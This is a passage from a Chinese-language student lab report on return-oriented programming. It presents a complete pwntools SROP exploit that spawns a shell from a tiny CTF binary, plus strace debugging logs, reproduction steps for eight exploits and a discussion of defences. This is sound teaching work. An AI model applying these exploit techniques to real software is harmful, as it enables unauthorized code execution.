`uc_flags` 这一行值得单独说明：两次 trigger 都写在 frame 的起始处，恰好覆盖 `uc_flags` 的低 7 字节。pwntools 生成的 frame 本来就把 `uc_flags` 设为 0，所以覆盖后仍然是 0；如果这里写了非零值，部分内核会拒绝这次 `rt_sigreturn`。这也是为什么 trigger 用 `b"\x00" * 7` 而不是任意填充字节。

#### 5.5.2 为什么不用其他方案

在 `smallest` 上，常见的替代路线都走不通：`ret2csu` 需要 `__libc_csu_init`，而这是静态 stripped 的 268 字节 ELF，没有；`ret2dlresolve` 需要一个可写的已知段来放伪造的重定位结构，而它唯一的 LOAD 段是 `R E`，`.bss`/`data` 都不存在；`mprotect`+shellcode 需要先知道 libc 或一个可写的已知页，同样不满足。单次 `rt_sigreturn` 也只能做一件事：要么 `read` 到已知地址，要么 `execve`，无法在“读入 `/bin/sh`”和“执行它”之间同时完成。因此“泄露栈 → 第一次 sigreturn 读 → 第二次 sigreturn execve”是最小可行路线，也正好展示了 SROP 作为“系统调用链”的用法（把 `rip` 指回 `syscall`、把 `rsp` 指向下一帧）。

### 5.6 完整 exploit 代码（节选）

```python
START, SYSCALL = 0x4000B0, 0x4000BE
p = process("./smallest")

# ---- stage 0: leak a stack pointer --------------------------------
p.send(p64(START) * 3)        # 3 qwords; ret -> START
p.send(b"\xb3")               # 1-byte read: rax=1, ret -> 0x4000b3
leak = p.recvn(0x400)         # write(1, rsp+16, 0x400)
A = u64(leak[8:16]) - 0x200   # envp[0] - margin

# ---- stage 1: read(0, A, 0x400) ----------------------------------
f1 = SigreturnFrame()
f1.rax, f1.rdi, f1.rsi, f1.rdx = constants.SYS_read, 0, A, 0x400
f1.rsp, f1.rip = A, SYSCALL
p.send(p64(START) + b"\x00" * 8 + bytes(f1))
p.send(p64(SYSCALL) + b"\x00" * 7)   # 15 bytes -> rax=15 -> rt_sigreturn

# ---- stage 2: execve("/bin/sh", argv, 0) -------------------------
string_off = 16 + len(bytes(f1))     # pwntools frame is 304 bytes -> 0x140
f2 = SigreturnFrame()
f2.rax, f2.rdi = constants.SYS_execve, A + string_off
f2.rsi, f2.rdx = A + string_off + 8, 0
f2.rsp, f2.rip = A, SYSCALL
payload = (p64(START) + b"\x00" * 8 + bytes(f2)
           + b"/bin/sh\x00" + p64(A + string_off) + p64(0))
p.send(payload)
p.send(p64(SYSCALL) + b"\x00" * 7)   # second rt_sigreturn -> execve
```

这段代码里每一行的“为什么”都在 5.3–5.5 中展开。两个特别容易写错的点：`rt_sigreturn` 只由 `rax=15` 决定，`rip` 指向 `syscall` 只是让它执行；`read` 的 15 字节必须是独立的一次写入，否则 `rax` 会变成合并后的字节数（例如 328），`syscall` 就会变成一次无效调用。

### 5.7 调试记录：从 `execve("")` 到 shell

SROP 的调试比普通 ROP 更依赖“看内核在做什么”。`strace -f -e trace=read,write,rt_sigreturn,execve` 给出了完整链路：

```text
19  read(0, ..., 1024) = 24
19  read(0, ..., 1024) = 1
19  write(1, ..., 1024) = 1024
19  read(0, ..., 1024) = 320
19  read(0, ..., 1024) = 15
19  rt_sigreturn({mask=[]}) = 0
19  read(0, ..., 1024) = 328
19  read(0, ..., 1024) = 15
19  rt_sigreturn({mask=[]}) = 59
19  execve("", NULL, NULL) = -1 ENOENT
```

第 7 行的 328 字节说明第一次 `read(0, A, 0x400)` 把 `"/bin/sh"` 也读进去了，但字符串在 payload 中的偏移与 `frame2.rdi` 不一致；第 10 行的空字符串确认了这一点。把字符串移到 `0x140` 后，`comm` 变成 `sh`，验证通过。

![图 11：SROP 真实运行（两次 rt_sigreturn，execve 起 shell）](assets/term_08_srop.png)

### 5.8 SROP 的通用性与防御

SROP 的强大在于它把“设置寄存器”这件 ROP 中最琐碎的事，交给内核的 signal 恢复逻辑一次性完成。只要目标满足“能控制栈 + 有一个 `syscall` + 能把 `rax` 设为 15”，就可以绕过“缺少 `pop` gadget”的限制。它的代价是需要一个可写、可预测的 frame 地址，因此 ASLR 下通常要先泄露栈。

防御上，现代内核与工具链在几个层面增加了难度：`rt_sigreturn` 的 frame 校验、`CONFIG_X86_SMAP`/SMEP、CET 的 shadow stack（`SHSTK`）与间接分支跟踪（`IBT`），以及编译器的 `-fcf-protection`。本实验的 `smallest` 没有这些保护，因此 SROP 可以稳定复现；在启用 CET shadow stack 的进程上，伪造的 `rip` 无法通过返回地址校验，SROP 会失效。

## 6. 工程实现与可复现性

### 6.1 目录结构

```text
rop-lab-ex2a/
├── 01_ret2text/ ... 08_advanced_srop/   # 题目源码与二进制
├── docker/
│   ├── Dockerfile                       # Ubuntu 22.04 + libc6-i386 + pwntools
│   └── build.sh
├── exploits/
│   ├── common.py                        # checksec / libc 偏移 / shell 验证
│   ├── 01_ret2text.py ... 08_advanced_srop.py
│   └── ...
├── docs/
│   ├── report.md                        # 本报告
│   ├── build_report.py                  # Markdown -> PDF / DOCX
│   ├── make_figures.py                  # 由真实日志生成终端图
│   ├── assets/                          # 图
│   └── evidence/                        # 8 个 exploit 的完整终端日志
├── typings/pwn/                         # 编辑器用的 pwntools 类型桩
├── pyrightconfig.json / ruff.toml
└── README.md
```

### 6.2 一键复现

```bash
# 1) 构建镜像（只需一次）
bash docker/build.sh

# 2) 运行任意一题
docker run --rm -e TERM=xterm -v "$PWD":/workspace \
  -w /workspace/exploits rop-ex2a-env:latest python3 -u 07_medium_ret2csu.py

# 3) 全部 8 题
bash scripts/run_all.sh
```

每个 exploit 都是独立可执行的 `python3` 脚本：先打印 `checksec` 与关键地址，再构造 payload、起进程、拿 shell，最后用 `echo PWNED::<tag>` + `id` 做**可验证的成功判据**（而不是“看起来像 shell”）。`common.py` 的 `verify_shell()` 统一完成这件事。

### 6.3 验证结果

| # | exploit | 关键偏移 / 地址 | 验证 |
|---|---|---|---|
| 01 | `01_ret2text.py` | offset 112；`0x0804863a` | `PWNED::ret2text` |
| 02 | `02_ret2shellcode.py` | 112 / 116；栈泄露 | `PWNED::ret2shellcode` |
| 03 | `03_ret2syscall.py` | 112；`int 0x80` | `PWNED::ret2syscall` |
| 04 | `04_ret2libc1.py` | 112；`system@plt` | `PWNED::ret2libc1` |
| 05 | `05_ret2libc2.py` | 112；`gets`+`system` | `PWNED::ret2libc2` |
| 06 | `06_ret2libc3.py` | 112 / 104；GOT 泄露 | `PWNED::ret2libc3` |
| 07 | `07_medium_ret2csu.py` | 136；csu 链 | `PWNED::ret2csu` |
| 08 | `08_advanced_srop.py` | frame 304；`0x140` | `PWNED::srop` |

8/8 全部通过；完整终端输出见 `docs/evidence/`，视频为 `梁献中_202628015059042_ex2A_play.mp4`。

### 6.4 踩坑与修复清单

| 现象 | 根因 | 修复 |
|---|---|---|
| ret2shellcode 跳到 `buf2` 后 SIGSEGV | 现代内核 `.bss` 为 `rw-`，`READ_IMPLIES_EXEC` 不再传播到文件映射 | `printf` 泄露栈，`gets` 写 shellcode 到栈 |
| 第二次进入 `main` 后覆盖不到返回地址 | `and esp, 0xfffffff0` 使偏移随入口对齐变化 | 用公式/cyclic 实测：02 用 116，06 用 104 |
| `system` 内部 `movaps` 崩溃 | glibc 2.35 要求 16 字节栈对齐 | 07 的链中加两个 `ret` |
| SROP `execve("")` | pwntools amd64 sigframe 是 304 字节，字符串偏移写错 | 字符串放到 `16 + 304 = 0x140` |
| 拿到 shell 后首条命令丢失 | shell 启动与 pwntools 发送存在竞态 | `verify_shell` 先 sleep 0.3s，再发命令 |
| 栈地址含 `0x0a` 导致 `gets` 截断 | 栈指针随机，低字节可能恰好是换行 | 过滤 `0x0a`，必要时重开进程重试 |

## 7. 方法论总结

1. **先验证环境假设，再复用课堂方案。** `buf2` 的 RWX 假设在 2026 年的内核上已经不成立。ret2shellcode 的“标准答案”必须以 `checksec`、`/proc/<pid>/maps` 的实测为准；保留 `--naive-buf2` 作为反例，比悄悄换方案更有说服力。
2. **信息泄露优先于“猜地址”。** 02、06、08 都先用一个合法调用（`printf`/`puts`/`write`）泄露地址，再把后续 payload 落到已知地址。ASLR 下，“先泄后打”比暴力枚举可靠得多。
3. **栈是一个精确的布局问题，不是“填多少 A”的问题。** 偏移要由 `buf` 到 `ebp` 的距离推导，并考虑 `main` 的对齐；返回地址之后每个 qword 的角色（参数、假返回地址、弹栈占位）都要写清楚。
4. **`ret` 也是 gadget。** 它既能推进栈，也能做 8 字节对齐；07 的 `movaps` 问题就是靠两个 `ret` 解决的。
5. **调试要看到“内核/库”的一侧。** SROP 的 `execve("")` 如果只看用户态反汇编很难定位；`strace` 把 `rt_sigreturn` 的返回值和 `execve` 的参数直接摊开，问题一目了然。
6. **成功判据要可验证。** 每个 exploit 最后执行 `echo PWNED::<tag>` 和 `id`，把“拿到 shell”变成可重复的断言，而不是截图里的一个 `$`。

关于“没有靶机 libc”的问题，我的看法是：**libc 识别是工程问题，不是利用原理问题**。原理上，只要有一个任意地址读（或一次泄露），就能用 DynELF 解析出 `system` 与 `"/bin/sh"`；工程上，libcSearcher/libc-database/libc.rip 提供了基于符号低 12 位的特征匹配，但都有覆盖不全、版本冲突的局限。最稳的做法是“泄露多个符号 + 交叉验证”，并把“基址页对齐”“候选 libc 的 system 偏移”作为硬约束；这与本实验 06 中先算基址、再断言页对齐的做法是一致的。

## 8. 参考资料

- CTF Wiki：Basic ROP、Medium ROP、Advanced ROP / SROP。https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/
- Nightmare：ROP。https://guyinatuxedo.github.io/rop.html
- ired.team：Return to libc。https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc
- Erik Bosman et al. *Framing Signals — A Return to Portable Shellcode*, IEEE S&P 2014.
- pwntools 文档（ELF、ROP、SigreturnFrame）。https://docs.pwntools.com/
- Linux `man 2 rt_sigreturn`、`man 2 execve`、`man 2 read`。
- System V AMD64 ABI（寄存器与 16 字节栈对齐）。
- glibc 2.35 源码：`sysdeps/unix/sysv/linux/x86_64/__libc_csu_init` 与 `stdlib/system.c`。

## 附录：仓库与证据

- 源码仓库：https://github.com/Seegin/UCAS-Security-EX2A-ROP
- 8 个 exploit：`exploits/01_ret2text.py` … `exploits/08_advanced_srop.py`
- 终端证据：`docs/evidence/01_ret2text.txt` … `docs/evidence/08_advanced_srop.txt`
- 一键运行：`scripts/run_all.sh`
- 报告构建：`python3 docs/build_report.py`（生成 PDF 与 DOCX）

> **AI 协同说明**：按照课堂关于“人与 AI 合理分工”的建议，题目分析、利用路线选择、偏移推导、调试与最终验证由作者主导；重复性的脚本骨架、图表排版与文档润色借助 AI 编码助手加速完成。所有结论都以仓库中可复现的脚本与日志为准。
